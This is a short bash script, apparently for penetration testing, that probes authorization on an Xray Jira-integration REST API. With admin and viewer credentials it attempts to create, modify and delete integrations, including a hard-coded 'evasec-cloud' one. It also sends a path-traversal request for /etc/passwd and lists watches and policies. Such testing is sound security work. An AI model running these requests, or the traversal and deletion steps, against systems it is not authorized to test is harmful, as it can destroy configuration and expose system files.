#!/bin/bash
#
# Broken Access Control probe — tests authorization boundaries on the
# Xray Jira integration REST API.
#
set -euo pipefail

: "${JF_URL:?Set JF_URL}"
: "${JF_USER:?Set JF_USER}"
: "${JF_PASSWORD:?Set JF_PASSWORD}"

echo "====================================="
echo " Broken Access Control Testing"
echo " Target: ${JF_URL}"
echo "====================================="
echo ""

# ── Helper ──
jf_api() {
    local method=$1 path=$2; shift 2
    curl -s -w "\n---HTTP:%{http_code}---" \
        -u "${JF_USER}:${JF_PASSWORD}" \
        -X "$method" "${JF_URL}${path}" \
        -H "Content-Type: application/json" \
        -H "Accept: application/json" \
        "$@" 2>/dev/null
}

echo "[1] GET all integrations (admin) ..."
jf_api GET /api/v1/ticketing/jira-integrations
echo ""
echo ""

echo "[2] Attempting to create integration as non-admin ..."
echo "    (Replace credentials below with a viewer/reader account)"
curl -s -w "\n---HTTP:%{http_code}---" \
    -u "viewer:ViewerPass123" \
    -X POST "${JF_URL}/api/v1/ticketing/jira-integrations" \
    -H "Content-Type: application/json" \
    -d '{
        "connection_name": "bac-test-viewer",
        "auth_type": "basic",
        "username": "test@test.com",
        "password": "test",
        "installation_type": "cloud",
        "jira_server_url": "https://evasec.atlassian.net",
        "skip_proxy": false
    }' 2>/dev/null
echo ""
echo ""

echo "[3] Attempting to update an existing integration ..."
jf_api PUT /api/v1/ticketing/jira-integrations/evasec-cloud \
    -d '{"skip_proxy": true}'
echo ""
echo ""

echo "[4] Attempting to delete an integration ..."
jf_api DELETE /api/v1/ticketing/jira-integrations/evasec-cloud
echo ""
echo ""

echo "[5] Attempting path traversal in integration name ..."
jf_api GET "/api/v1/ticketing/jira-integrations/..%2f..%2f..%2fetc%2fpasswd"
echo ""
echo ""

echo "[6] Attempting to list Xray watches (may leak project info) ..."
jf_api GET /api/v2/watches
echo ""
echo ""

echo "[7] Attempting to list Xray policies ..."
jf_api GET /api/v2/policies
echo ""
echo ""

echo "====================================="
echo " BAC testing complete."
echo " Review for:"
echo "   - 200 responses where 403 was expected"
echo "   - Data leakage in error messages"
echo "   - Missing authorization checks"
echo "====================================="
